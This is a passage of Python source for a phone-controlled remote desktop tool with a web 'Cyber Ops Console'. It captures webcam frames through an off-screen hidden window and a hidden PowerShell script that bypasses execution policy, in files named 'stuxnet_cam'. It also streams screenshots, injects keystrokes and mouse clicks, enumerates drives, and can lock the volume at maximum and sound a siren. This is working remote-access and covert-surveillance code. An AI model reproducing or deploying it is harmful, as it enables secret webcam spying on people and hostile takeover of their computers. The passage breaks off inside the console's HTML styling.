    except Exception:
        pass
    try:
        with open(path, "rb") as f_in:
            data = f_in.read()
        if data.startswith(b"BM"):
            img = Image.open(io.BytesIO(data))
            img.load()
            return img
        if len(data) < 40:
            return None
        hdr_size = struct.unpack_from("<I", data, 0)[0]
        if hdr_size == 12:
            bitcount = struct.unpack_from("<H", data, 10)[0]
            palette = (1 << bitcount) * 3 if bitcount <= 8 else 0
            extra = 0
        else:
            bitcount = struct.unpack_from("<H", data, 14)[0]
            compression = struct.unpack_from("<I", data, 16)[0]
            clrused = struct.unpack_from("<I", data, 32)[0]
            if bitcount <= 8:
                palette = (clrused or (1 << bitcount)) * 4
            else:
                palette = 0
            extra = 0
            if hdr_size == 40 and compression == 3 and bitcount in (16, 32):
                extra = 12
            elif hdr_size == 40 and compression == 6 and bitcount in (16, 32):
                extra = 16
        off_bits = 14 + hdr_size + extra + palette
        bmp = b"BM" + struct.pack("<IHHI", 14 + len(data), 0, 0, off_bits) + data
        img = Image.open(io.BytesIO(bmp))
        img.load()
        return img
    except Exception:
        return None


def _capture_camera_winrt_jpeg(quality=70, max_w=640):
    """Fallback kamera Windows via WinRT MediaCapture (PowerShell 5.1)."""
    global WINRT_CAMERA_LAST_ERROR
    WINRT_CAMERA_LAST_ERROR = ""
    if os.name != "nt":
        return None
    tmp_root = tempfile.gettempdir()
    script = os.path.join(tmp_root, "stuxnet_cam_winrt.ps1")
    out_path = os.path.join(
        tmp_root, "stuxnet_cam_winrt_%d_%d.jpg" % (os.getpid(), int(time.time() * 1000))
    )
    try:
        with open(script, "w", encoding="ascii") as f_out:
            f_out.write(WINRT_CAMERA_PS)
    except Exception as exc:
        WINRT_CAMERA_LAST_ERROR = "Gagal menulis script WinRT: %s" % exc
        return None
    try:
        proc = subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-Sta",
             "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden",
             "-File", script, "-OutPath", out_path],
            capture_output=True, text=True, timeout=12,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
    except subprocess.TimeoutExpired:
        WINRT_CAMERA_LAST_ERROR = "WinRT timeout."
        try:
            if os.path.exists(out_path):
                os.remove(out_path)
        except Exception:
            pass
        return None
    except Exception as exc:
        WINRT_CAMERA_LAST_ERROR = "WinRT tidak tersedia: %s" % exc
        return None
    try:
        if os.path.isfile(out_path) and os.path.getsize(out_path) > 1000:
            from PIL import Image
            with Image.open(out_path) as im:
                im.load()
                img = im.convert("RGB")
            if img.width > max_w:
                ratio = max_w / float(img.width)
                img = img.resize((max_w, int(img.height * ratio)))
            buf = io.BytesIO()
            img.save(buf, format="JPEG", quality=quality)
            data = buf.getvalue()
            if data and len(data) > 1000:
                return data
        err = (proc.stderr or proc.stdout or "").strip()
        if err:
            lines = [ln.strip() for ln in err.splitlines() if ln.strip()]
            WINRT_CAMERA_LAST_ERROR = lines[-1][:180]
        else:
            WINRT_CAMERA_LAST_ERROR = "WinRT tidak menghasilkan gambar (kode %s)." % proc.returncode
    except Exception as exc:
        WINRT_CAMERA_LAST_ERROR = "WinRT decode error: %s" % exc
    finally:
        try:
            if os.path.exists(out_path):
                os.remove(out_path)
        except Exception:
            pass
    return None


def capture_camera_jpeg(quality=70, max_w=640):
    """Ambil 1 frame dari kamera laptop Windows (VFW avicap32), return bytes JPEG.

    Mencoba window tersembunyi lalu window off-screen (sebagian driver hanya
    mengalirkan frame kalau preview window dibuat visible). Tidak pernah fallback
    ke screenshot. Alasan gagal disimpan di CAMERA_LAST_ERROR untuk dashboard.
    """
    if os.name != "nt":
        return _camera_fail("Camera capture hanya tersedia di Windows.")
    now = time.time()
    if CAMERA_CACHE["bytes"] and (now - CAMERA_CACHE["ts"]) < 0.5:
        return CAMERA_CACHE["bytes"]
    global _CAMERA_PREFER_WINRT
    with CAMERA_CAPTURE_LOCK:
        if _CAMERA_PREFER_WINRT:
            winrt_data = _capture_camera_winrt_jpeg(quality=quality, max_w=max_w)
            if winrt_data:
                CAMERA_CACHE["bytes"] = winrt_data
                CAMERA_CACHE["ts"] = time.time()
                _camera_ok()
                return winrt_data
        try:
            import ctypes
            from ctypes import wintypes
            avicap = ctypes.WinDLL("avicap32", use_last_error=True)
            user32 = ctypes.WinDLL("user32", use_last_error=True)
        except Exception as exc:
            return _camera_fail("Gagal memuat avicap32: %s" % exc)

        avicap.capCreateCaptureWindowW.restype = wintypes.HWND
        avicap.capCreateCaptureWindowW.argtypes = [
            wintypes.LPCWSTR, wintypes.DWORD, ctypes.c_int, ctypes.c_int,
            ctypes.c_int, ctypes.c_int, wintypes.HWND, ctypes.c_int,
        ]
        user32.SendMessageTimeoutW.restype = ctypes.c_ssize_t
        user32.SendMessageTimeoutW.argtypes = [
            wintypes.HWND, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t,
            ctypes.c_uint, ctypes.c_uint, ctypes.POINTER(ctypes.c_size_t),
        ]
        user32.DestroyWindow.argtypes = [wintypes.HWND]
        user32.GetDesktopWindow.restype = wintypes.HWND
        user32.GetSystemMetrics.argtypes = [ctypes.c_int]
        user32.GetSystemMetrics.restype = ctypes.c_int
        user32.PeekMessageW.restype = wintypes.BOOL
        user32.PeekMessageW.argtypes = [
            ctypes.POINTER(wintypes.MSG), wintypes.HWND,
            ctypes.c_uint, ctypes.c_uint, ctypes.c_uint,
        ]
        user32.TranslateMessage.argtypes = [ctypes.POINTER(wintypes.MSG)]
        user32.DispatchMessageW.argtypes = [ctypes.POINTER(wintypes.MSG)]
        user32.OpenClipboard.argtypes = [wintypes.HWND]
        user32.OpenClipboard.restype = wintypes.BOOL
        user32.EmptyClipboard.restype = wintypes.BOOL
        user32.CloseClipboard.restype = wintypes.BOOL

        WM_CAP_DRIVER_CONNECT = 0x0400 + 10
        WM_CAP_DRIVER_DISCONNECT = 0x0400 + 11
        # Pesan unicode ada di WM_CAP_UNICODE_START (WM_USER+100), bukan 0x419.
        WM_CAP_FILE_SAVEDIBW = 0x0400 + 100 + 25
        WM_CAP_FILE_SAVEDIB = 0x0400 + 25
        WM_CAP_SET_PREVIEW = 0x0400 + 50
        WM_CAP_SET_OVERLAY = 0x0400 + 51
        WM_CAP_SET_PREVIEWRATE = 0x0400 + 52
        WM_CAP_SET_SCALE = 0x0400 + 53
        WM_CAP_GRAB_FRAME = 0x0400 + 60
        WM_CAP_GRAB_FRAME_NOSTOP = 0x0400 + 61
        WM_CAP_EDIT_COPY = 0x0400 + 30
        WM_QUIT = 0x0012
        SMTO_ABORTIFHUNG = 0x0002
        PM_REMOVE = 0x0001

        def send_cap(hwnd, msg, wp=0, lp=0, timeout_ms=1500):
            """SendMessageTimeoutW biar driver kamera macet tidak membekukan demo."""
            try:
                result = ctypes.c_size_t(0)
                ok = user32.SendMessageTimeoutW(
                    hwnd, msg, wp, lp, SMTO_ABORTIFHUNG, timeout_ms,
                    ctypes.byref(result),
                )
                return result.value if ok else 0
            except Exception:
                return 0

        def pump_messages(hwnd, duration_ms):
            """Proses pesan window supaya callback driver kamera ikut jalan."""
            try:
                msg = wintypes.MSG()
                end = time.time() + (duration_ms / 1000.0)
                while time.time() < end:
                    while user32.PeekMessageW(
                        ctypes.byref(msg), None, 0, 0, PM_REMOVE
                    ):
                        if msg.message == WM_QUIT:
                            return
                        user32.TranslateMessage(ctypes.byref(msg))
                        user32.DispatchMessageW(ctypes.byref(msg))
                    time.sleep(0.01)
            except Exception:
                pass

        def remove_quiet(path):
            try:
                if os.path.exists(path):
                    os.remove(path)
            except Exception:
                pass

        def save_dib(hwnd, path):
            """Coba SAVEDIBW unicode, lalu SAVEDIB ANSI sebagai fallback."""
            try:
                remove_quiet(path)
                buf = ctypes.create_unicode_buffer(path)
                send_cap(
                    hwnd, WM_CAP_FILE_SAVEDIBW, 0,
                    ctypes.cast(buf, ctypes.c_void_p).value,
                )
                if os.path.isfile(path) and os.path.getsize(path) >= 100:
                    return True
            except Exception:
                pass
            try:
                remove_quiet(path)
                abuf = ctypes.create_string_buffer(path.encode("mbcs", "replace"))
                send_cap(
                    hwnd, WM_CAP_FILE_SAVEDIB, 0,
                    ctypes.cast(abuf, ctypes.c_void_p).value,
                )
                return bool(os.path.isfile(path) and os.path.getsize(path) >= 100)
            except Exception:
                return False

        def clipboard_image(hwnd):
            """Fallback ambil frame via clipboard (WM_CAP_EDIT_COPY -> CF_DIB)."""
            try:
                from PIL import ImageGrab
            except Exception:
                return None
            try:
                user32.OpenClipboard(None)
                user32.EmptyClipboard()
                user32.CloseClipboard()
            except Exception:
                pass
            send_cap(hwnd, WM_CAP_SET_PREVIEW, 1, 0, 800)
            send_cap(hwnd, WM_CAP_SET_PREVIEWRATE, 66, 0, 800)
            pump_messages(hwnd, 250)
            send_cap(hwnd, WM_CAP_GRAB_FRAME_NOSTOP, 0, 0, 1500)
            pump_messages(hwnd, 120)
            send_cap(hwnd, WM_CAP_EDIT_COPY, 0, 0, 1500)
            pump_messages(hwnd, 150)
            try:
                clip = ImageGrab.grabclipboard()
            except Exception:
                return None
            if clip is not None and hasattr(clip, "convert") and hasattr(clip, "size"):
                try:
                    return clip.convert("RGB")
                except Exception:
                    return None
            return None

        def grab_frame(hwnd, path):
            """Coba preview+grab, grab nostop, preview off, lalu clipboard.

            Kembalikan (PIL.Image|None, detail_error).
            """
            strategies = (
                (1, WM_CAP_GRAB_FRAME),
                (1, WM_CAP_GRAB_FRAME_NOSTOP),
            )
            details = []
            for preview_on, grab_msg in strategies:
                send_cap(hwnd, WM_CAP_SET_PREVIEW, preview_on, 0, 800)
                if preview_on:
                    send_cap(hwnd, WM_CAP_SET_PREVIEWRATE, 66, 0, 800)
                pump_messages(hwnd, 250)
                send_cap(hwnd, grab_msg, 0, 0)
                pump_messages(hwnd, 120)
                if save_dib(hwnd, path):
                    img = _dib_to_pil(path)
                    if img is not None:
                        return img, ""
                    details.append("DIB tersimpan tapi gagal didekode")
                else:
                    details.append("SAVEDIB tidak menghasilkan file")
                time.sleep(0.1)
            clip = clipboard_image(hwnd)
            if clip is not None:
                return clip, ""
            details.append("clipboard kosong")
            uniq = []
            for item in details:
                if item not in uniq:
                    uniq.append(item)
            return None, "; ".join(uniq) or "tidak ada frame"

        tmp = os.path.join(
            tempfile.gettempdir(),
            "stuxnet_cam_%d_%d.dib" % (os.getpid(), int(time.time() * 1000)),
        )
        last_error = "Kamera tidak terdeteksi."
        screen_w = user32.GetSystemMetrics(0) or 1280
        screen_h = user32.GetSystemMetrics(1) or 720
        # style, x, y: coba hidden lalu visible on-screen kecil
        # (sebagian driver hanya mengalirkan frame jika window tampil).
        attempts = [
            (0x80000000, -32000, -32000),
            (0x90000000, max(0, screen_w - 170), max(0, screen_h - 130)),
        ]
        for style, pos_x, pos_y in attempts:
            hwnd = None
            try:
                ctypes.set_last_error(0)
                hwnd = avicap.capCreateCaptureWindowW(
                    "STUXNET_CAM", style, pos_x, pos_y, 160, 120,
                    user32.GetDesktopWindow(), 0,
                )
                if not hwnd:
                    err = ctypes.get_last_error()
                    last_error = "Gagal membuat capture window kamera (kode %d)." % err
                    continue

                connected = False
                for idx in range(2):
                    if send_cap(hwnd, WM_CAP_DRIVER_CONNECT, idx, 0, 2000):
                        connected = True
                        break
                if not connected:
                    last_error = (
                        "Kamera tidak bisa dibuka (driver 0-1 gagal). "
                        "Cek izin Privacy > Camera / pastikan kamera tidak dipakai aplikasi lain."
                    )
                    continue

                send_cap(hwnd, WM_CAP_SET_OVERLAY, 0, 0, 1000)
                send_cap(hwnd, WM_CAP_SET_SCALE, 1, 0, 1000)
                pump_messages(hwnd, 250)
                img, frame_detail = grab_frame(hwnd, tmp)
                if img is None:
                    last_error = (
                        "Kamera terbuka tapi frame gagal diambil/disimpan"
                        + (" (%s)." % frame_detail if frame_detail else ".")
                    )
                    continue
                if img.width > max_w:
                    ratio = max_w / float(img.width)
                    img = img.resize((max_w, int(img.height * ratio)))
                out = io.BytesIO()
                img.save(out, format="JPEG", quality=quality)
                data = out.getvalue()
                if data and len(data) > 1000:
                    CAMERA_CACHE["bytes"] = data
                    CAMERA_CACHE["ts"] = time.time()
                    _CAMERA_PREFER_WINRT = False
                    _camera_ok()
                    return data
                last_error = "Frame kamera kosong."
            except Exception as exc:
                last_error = "Error kamera: %s" % exc
            finally:
                if hwnd:
                    try:
                        send_cap(hwnd, WM_CAP_SET_PREVIEW, 0, 0, 1000)
                    except Exception:
                        pass
                    try:
                        send_cap(hwnd, WM_CAP_DRIVER_DISCONNECT, 0, 0, 1500)
                    except Exception:
                        pass
                    try:
                        user32.DestroyWindow(hwnd)
                    except Exception:
                        pass
                remove_quiet(tmp)
        winrt_data = _capture_camera_winrt_jpeg(quality=quality, max_w=max_w)
        if winrt_data:
            _CAMERA_PREFER_WINRT = True
            CAMERA_CACHE["bytes"] = winrt_data
            CAMERA_CACHE["ts"] = time.time()
            _camera_ok()
            return winrt_data
        if WINRT_CAMERA_LAST_ERROR:
            last_error = "%s | WinRT: %s" % (last_error[:120], WINRT_CAMERA_LAST_ERROR[:140])
        return _camera_fail(last_error)


def capture_screen_jpeg(quality=55, max_w=1024):
    """Mengambil screenshot layar Windows dan mengembalikan bytes JPEG terkompresi."""
    now = time.time()
    if SCREEN_CACHE["bytes"] and (now - SCREEN_CACHE["ts"]) < 0.07:
        return SCREEN_CACHE["bytes"]

    # 1. Gunakan PIL ImageGrab jika tersedia
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab()
        if img.width > max_w:
            ratio = max_w / float(img.width)
            new_h = int(img.height * ratio)
            img = img.resize((max_w, new_h))
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=quality)
        data = buf.getvalue()
        SCREEN_CACHE["bytes"] = data
        SCREEN_CACHE["ts"] = now
        return data
    except Exception:
        pass

    # 2. Fallback PowerShell -> JPEG dikirim sebagai teks base64 (lebih aman
    #    daripada menulis byte mentah ke stdout)
    if os.name == "nt":
        try:
            ps = (
                "Add-Type -AssemblyName System.Drawing; "
                "Add-Type -AssemblyName System.Windows.Forms; "
                "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; "
                "$bmp=New-Object System.Drawing.Bitmap($b.Width,$b.Height); "
                "$g=[System.Drawing.Graphics]::FromImage($bmp); "
                "$g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size); "
                "$ms=New-Object System.IO.MemoryStream; "
                "$bmp.Save($ms,[System.Drawing.Imaging.ImageFormat]::Jpeg); "
                "[Console]::Write([Convert]::ToBase64String($ms.ToArray())); "
                "$g.Dispose();$bmp.Dispose();$ms.Dispose();"
            )
            res = subprocess.check_output(
                ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
                stderr=subprocess.DEVNULL,
                timeout=8,
            )
            encoded = res.decode("ascii", errors="ignore").strip()
            data = base64.b64decode(encoded) if encoded else b""
            if data.startswith(b"\xff\xd8") and len(data) > 1000:
                SCREEN_CACHE["bytes"] = data
                SCREEN_CACHE["ts"] = now
                return data
        except Exception:
            pass

    return FALLBACK_JPEG

def move_mouse_abs(x_pct, y_pct):
    """Memindahkan kursor mouse ke koordinat persentase (0-100%)."""
    if os.name == "nt":
        try:
            import ctypes
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            target_x = max(0, min(sw - 1, int(sw * (x_pct / 100.0))))
            target_y = max(0, min(sh - 1, int(sh * (y_pct / 100.0))))
            ctypes.windll.user32.SetCursorPos(target_x, target_y)
            return target_x, target_y
        except Exception:
            pass
    return 0, 0

def move_mouse_delta(dx, dy):
    """Menggeser kursor mouse secara relatif (Virtual Trackpad HP)."""
    if os.name == "nt":
        try:
            import ctypes
            ctypes.windll.user32.mouse_event(0x0001, int(dx), int(dy), 0, 0)
        except Exception:
            pass

def click_mouse_action(btn="left", double=False):
    """Menjalankan klik mouse fisik di Windows."""
    if os.name == "nt":
        try:
            import ctypes
            if btn == "left":
                ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
                time.sleep(0.015)
                ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
                if double:
                    time.sleep(0.07)
                    ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
                    time.sleep(0.015)
                    ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
            elif btn == "right":
                ctypes.windll.user32.mouse_event(0x0008, 0, 0, 0, 0)
                time.sleep(0.015)
                ctypes.windll.user32.mouse_event(0x0010, 0, 0, 0, 0)
            elif btn == "middle":
                ctypes.windll.user32.mouse_event(0x0020, 0, 0, 0, 0)
                time.sleep(0.015)
                ctypes.windll.user32.mouse_event(0x0040, 0, 0, 0, 0)
            elif btn == "scroll_up":
                ctypes.windll.user32.mouse_event(0x0800, 0, 0, 120, 0)
            elif btn == "scroll_down":
                ctypes.windll.user32.mouse_event(0x0800, 0, 0, -120, 0)
        except Exception:
            pass

_VK_NAME_MAP = {
    "Enter": 0x0D, "Backspace": 0x08, "Tab": 0x09, "Escape": 0x1B,
    "Delete": 0x2E, "Insert": 0x2D, " ": 0x20, "Space": 0x20,
    "ArrowUp": 0x26, "ArrowDown": 0x28, "ArrowLeft": 0x25, "ArrowRight": 0x27,
    "Home": 0x24, "End": 0x23, "PageUp": 0x21, "PageDown": 0x22,
    "CapsLock": 0x14, "Meta": 0x5B, "OS": 0x5B,
    **{f"F{i}": 0x6F + i for i in range(1, 13)},
}

def _win_press_vk(vk, modifiers=()):
    import ctypes
    u32 = ctypes.windll.user32
    for m in modifiers:
        u32.keybd_event(m, 0, 0, 0)
    u32.keybd_event(vk, 0, 0, 0)
    u32.keybd_event(vk, 0, 2, 0)
    for m in reversed(modifiers):
        u32.keybd_event(m, 0, 2, 0)

def send_keyboard_action(act, text="", key="", ctrl=False, alt=False, shift=False, meta=False):
    """Mengirim tombol keyboard realtime atau ketikan teks ke Windows/Linux."""
    if os.name == "nt":
        try:
            import ctypes
            u32 = ctypes.windll.user32
            if act == "key" and key:
                mods = []
                if ctrl:
                    mods.append(0x11)
                if alt:
                    mods.append(0x12)
                if shift:
                    mods.append(0x10)
                if meta:
                    mods.append(0x5B)

                if key in _VK_NAME_MAP:
                    _win_press_vk(_VK_NAME_MAP[key], mods)
                    return
                if len(key) == 1:
                    scan = u32.VkKeyScanW(ord(key))
                    if scan != -1:
                        vk = scan & 0xFF
                        need_shift = bool((scan >> 8) & 1)
                        if need_shift and 0x10 not in mods:
                            mods.append(0x10)
                        _win_press_vk(vk, mods)
                        return
                return

            if act == "win":
                _win_press_vk(0x5B)
            elif act == "desktop":
                _win_press_vk(0x44, (0x5B,))
            elif act == "explorer":
                _win_press_vk(0x45, (0x5B,))
            elif act == "enter":
                _win_press_vk(0x0D)
            elif act == "esc":
                _win_press_vk(0x1B)
            elif act == "backspace":
                _win_press_vk(0x08)
            elif act == "type" and text:
                for ch in text:
                    scan = u32.VkKeyScanW(ord(ch))
                    if scan != -1:
                        vk = scan & 0xFF
                        mods = (0x10,) if ((scan >> 8) & 1) else ()
                        _win_press_vk(vk, mods)
        except Exception:
            pass
    else:
        if act == "key" and key:
            parts = []
            if ctrl:
                parts.append("ctrl")
            if alt:
                parts.append("alt")
            if shift:
                parts.append("shift")
            if meta:
                parts.append("super")
            xkey = {"Enter": "Return", "Escape": "Escape", "Backspace": "BackSpace", " ": "space", "ArrowUp": "Up", "ArrowDown": "Down", "ArrowLeft": "Left", "ArrowRight": "Right"}.get(key, key)
            combo = "+".join(parts + [xkey]) if parts else xkey
            subprocess.Popen(["xdotool", "key", combo], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        elif act == "type" and text:
            subprocess.Popen(["xdotool", "type", "--delay", "0", text], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def clear_screen():
    if HEADLESS:
        return
    os.system("cls" if os.name == "nt" else "clear")

def set_system_volume(action):
    """Mengendalikan volume audio laptop dari HP."""
    # Saat lockdown aktif, perintah turunkan/mute dari mana pun diabaikan.
    if STATE.get("audio_lockdown") and action in ("down", "min", "mute"):
        STATE["current_volume"] = "LOCK 100% (DITOLAK)"
        return
    if action == "siren_start":
        start_continuous_siren()
        return
    elif action == "siren_stop":
        stop_continuous_siren()
        return

    if os.name == "nt":
        # VK_VOLUME_MUTE/DOWN/UP = 0xAD/0xAE/0xAF. SendKeys([char]173)=dll
        # kode virtual-key, bukan karakter, jadi sering tidak berefek.
        vks = {"mute": 0xAD, "up": 0xAF, "down": 0xAE, "max": 0xAF, "min": 0xAE}
        counts = {"mute": 1, "up": 10, "down": 10, "max": 50, "min": 50}
        if action not in vks:
            return
        done = False
        try:
            import ctypes
            u32 = ctypes.windll.user32
            for _ in range(counts[action]):
                u32.keybd_event(vks[action], 0, 0, 0)
                u32.keybd_event(vks[action], 0, 0x0002, 0)
            done = True
        except Exception:
            done = False
        if not done:
            special = {0xAD: "VOLUME_MUTE", 0xAE: "VOLUME_DOWN", 0xAF: "VOLUME_UP"}[vks[action]]
            ps = ('Add-Type -AssemblyName System.Windows.Forms; '
                  'for($i=0;$i -lt %d;$i++){[System.Windows.Forms.SendKeys]::SendWait("{%s}")}'
                  % (counts[action], special))
            try:
                subprocess.Popen(["powershell", "-NoProfile", "-Command", ps])
            except Exception:
                pass
        if action == "mute":
            STATE["volume_muted"] = not bool(STATE.get("volume_muted", False))
            STATE["current_volume"] = "MUTE (SENYAP)" if STATE["volume_muted"] else "UNMUTE"
        elif action == "up":
            STATE["current_volume"] = "+10%"
        elif action == "down":
            STATE["current_volume"] = "-10%"
        elif action == "max":
            STATE["current_volume"] = "100% (MAKSIMAL)"
        elif action == "min":
            STATE["current_volume"] = "0% (MINIMAL)"
    else:
        if action == "mute":
            subprocess.Popen("pactl set-sink-mute @DEFAULT_SINK@ toggle 2>/dev/null || amixer set Master toggle", shell=True)
            STATE["current_volume"] = "TOGGLE MUTE"
        elif action == "up":
            subprocess.Popen("pactl set-sink-volume @DEFAULT_SINK@ +15% 2>/dev/null || amixer set Master 15%+", shell=True)
            STATE["current_volume"] = "+15%"
        elif action == "down":
            subprocess.Popen("pactl set-sink-volume @DEFAULT_SINK@ -15% 2>/dev/null || amixer set Master 15%-", shell=True)
            STATE["current_volume"] = "-15%"
        elif action == "max":
            subprocess.Popen("pactl set-sink-volume @DEFAULT_SINK@ 100% 2>/dev/null || amixer set Master 100%", shell=True)
            STATE["current_volume"] = "100% MAKSIMAL"
        elif action == "min":
            subprocess.Popen("pactl set-sink-volume @DEFAULT_SINK@ 0% 2>/dev/null || amixer set Master 0%", shell=True)
            STATE["current_volume"] = "0% MINIMAL"

def set_system_brightness(level_pct):
    """Mengatur kecerahan layar laptop dari HP (5-100%)."""
    level_pct = max(5, min(100, int(level_pct)))
    STATE["current_brightness"] = level_pct
    if os.name == "nt":
        cmd = f'powershell -NoProfile -c "(Get-WmiObject -Namespace root/wmi -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1, {level_pct})"'
        subprocess.Popen(cmd, shell=True)
    else:
        subprocess.Popen(f'brightnessctl set {level_pct}% 2>/dev/null || xrandr --output $(xrandr | grep " connected" | cut -f1 -d " " | head -n1) --brightness {level_pct/100:.2f} 2>/dev/null', shell=True)

def get_real_ips():
    """Mendeteksi seluruh IP lokal aktif (Wi-Fi / LAN), mengabaikan 127.0.0.1."""
    ips = []
    
    # 1. Routing socket test
    for target in ["10.255.255.255", "192.168.1.1", "192.168.43.1", "8.8.8.8", "1.1.1.1"]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.2)
            s.connect((target, 1))
            ip = s.getsockname()[0]
            s.close()
            if ip and not ip.startswith("127.") and ip not in ips:
                ips.append(ip)
        except Exception:
            pass

    # 2. Hostname query
    try:
        host = socket.gethostname()
        for ip in socket.gethostbyname_ex(host)[2]:
            if not ip.startswith("127.") and ip not in ips:
                ips.append(ip)
    except Exception:
        pass

    # 3. Native OS commands
    if os.name == "nt":
        try:
            out = subprocess.check_output("ipconfig", shell=True, text=True, errors="ignore")
            for line in out.splitlines():
                if "IPv4" in line or "IP Address" in line:
                    parts = line.split(":")
                    if len(parts) > 1:
                        ip = parts[1].replace("(Preferred)", "").strip()
                        if ip and not ip.startswith("127.") and ip not in ips:
                            ips.append(ip)
        except Exception:
            pass
    else:
        try:
            out = subprocess.check_output("ip -br a", shell=True, text=True, errors="ignore")
            for line in out.splitlines():
                parts = line.split()
                if len(parts) >= 3 and parts[0] != "lo" and parts[1] == "UP":
                    for p in parts[2:]:
                        if "." in p and "/" in p:
                            ip = p.split("/")[0]
                            if ip and not ip.startswith("127.") and ip not in ips:
                                ips.append(ip)
        except Exception:
            pass

    return ips

def format_size(bytes_size):
    for unit in ['B', 'KB', 'MB', 'GB']:
        if bytes_size < 1024.0:
            return f"{bytes_size:.1f} {unit}"
        bytes_size /= 1024.0
    return f"{bytes_size:.1f} TB"

def get_available_roots():
    """Mendeteksi semua drive yang ada di laptop (C:, D:, dll di Windows, atau root/home di Linux)."""
    roots = []
    if os.name == "nt":
        for letter in string.ascii_uppercase:
            drive = f"{letter}:\\"
            if os.path.exists(drive):
                label = f"Local Disk ({letter}:)"
                if letter == "C":
                    label = "System Drive (C:)"
                elif letter == "D":
                    label = "Data Drive (D:)"
                roots.append({"label": label, "path": drive, "drive_letter": letter})
    else:
        home = os.path.expanduser("~")
        if os.path.exists(home):
            roots.append({"label": f"User Home ({home})", "path": home, "drive_letter": "~"})
        roots.append({"label": "Root System (/)", "path": "/", "drive_letter": "/"})
        for m in ["/media", "/run/media", "/mnt"]:
            if os.path.exists(m):
                roots.append({"label": f"Media Drives ({m})", "path": m, "drive_letter": "M"})
    return roots

def get_desktop_remote_html():
    return """<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>DCSC Cyber Ops Console &mdash; Remote Desktop</title>
  <style>
    :root {
      --bg-base: #050a14;
      --bg-panel: #0b1220;
      --bg-elevated: #111a2e;
      --border-subtle: rgba(56, 189, 248, 0.16);
      --border-strong: rgba(56, 189, 248, 0.42);
      --accent: #38bdf8;
      --accent-deep: #0284c7;
      --text-primary: #f8fafc;
      --text-muted: #94a3b8;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: radial-gradient(circle at top right, #0c1b36 0%, var(--bg-base) 55%); color: var(--text-primary); padding: 12px; display: flex; flex-direction: column; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 540px; }

    /* Brand Top Bar */
    .topbar { display: flex; flex-direction: column; gap: 10px; margin-bottom: 12px; padding: 12px 14px; background: var(--bg-panel); border: 1px solid var(--border-subtle); border-radius: 14px; }
    .brand-wrap { display: flex; align-items: center; justify-content: space-between; gap: 10px; }
    .brand-left { display: flex; align-items: center; gap: 10px; min-width: 0; }
    .brand-logo { width: 38px; height: 38px; border-radius: 9px; background: #f8fafc; padding: 3px; object-fit: contain; flex-shrink: 0; box-shadow: 0 2px 10px rgba(56, 189, 248, 0.25); }
    .brand-title { font-size: 15px; font-weight: 900; letter-spacing: 0.03em; color: var(--text-primary); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
    .brand-title span { color: var(--accent); }
    .brand-sub { font-size: 11px; color: var(--text-muted); margin-top: 1px; }
    .live-pill { display: inline-flex; align-items: center; gap: 6px; padding: 4px 10px; border-radius: 999px; background: rgba(16, 185, 129, 0.12); border: 1px solid rgba(16, 185, 129, 0.35); color: #34d399; font-size: 11px; font-weight: 800; flex-shrink: 0; }
    .live-dot { width: 7px; height: 7px; border-radius: 50%; background: #10b981; animation: blink 1.2s infinite alternate; }
    @keyframes blink { from { opacity: 0.35; } to { opacity: 1; } }

    .top-nav { display: flex; gap: 8px; width: 100%; }
    .tab-btn { flex: 1; text-align: center; padding: 9px 10px; border-radius: 10px; font-weight: 800; font-size: 12px; text-decoration: none; color: #fff; transition: background 0.15s ease; }
    .tab-active { background: linear-gradient(135deg, var(--accent-deep), #0369a1); box-shadow: 0 4px 12px rgba(2, 132, 199, 0.35); }
    .tab-inactive { background: var(--bg-elevated); color: var(--text-muted); border: 1px solid rgba(148, 163, 184, 0.12); }
    .tab-inactive:hover { color: #fff; border-color: var(--border-strong); }

    /* Screen Viewport */
    .screen-card { background: #020617; border: 1.5px solid var(--border-strong); border-radius: 14px; padding: 10px; margin-bottom: 10px; box-shadow: 0 12px 32px rgba(0, 0, 0, 0.65); }
    .screen-header { display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center; gap: 8px; margin-bottom: 8px; padding: 2px 4px; }
    .screen-meta { display: flex; align-items: center; gap: 10px; flex-wrap: wrap; }
    .screen-title { font-size: 11.5px; font-weight: 900; color: var(--accent); text-transform: uppercase; letter-spacing: 0.05em; }
    .stream-stats { font-size: 11px; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; color: #34d399; background: rgba(16, 185, 129, 0.1); padding: 3px 8px; border-radius: 6px; border: 1px solid rgba(16, 185, 129, 0.25); }
    .screen-actions { display: flex; gap: 6px; flex-wrap: wrap; }
    .mini-btn { background: var(--bg-elevated); border: 1px solid #334155; color: #f1f5f9; padding: 6px 10px; border-radius: 7px; font-size: 11px; font-weight: 800; cursor: pointer; transition: background 0.15s ease, border-color 0.15s ease; }
    .mini-btn:hover { border-color: var(--accent); }
    .mini-btn.active { background: rgba(2, 132, 199, 0.28); border-color: var(--accent); color: #7dd3fc; }

    .screen-box { width: 100%; border-radius: 10px; overflow: hidden; background: #000; position: relative; cursor: crosshair; touch-action: none; border: 1px solid #1e293b; outline: none; display: flex; justify-content: center; align-items: center; }
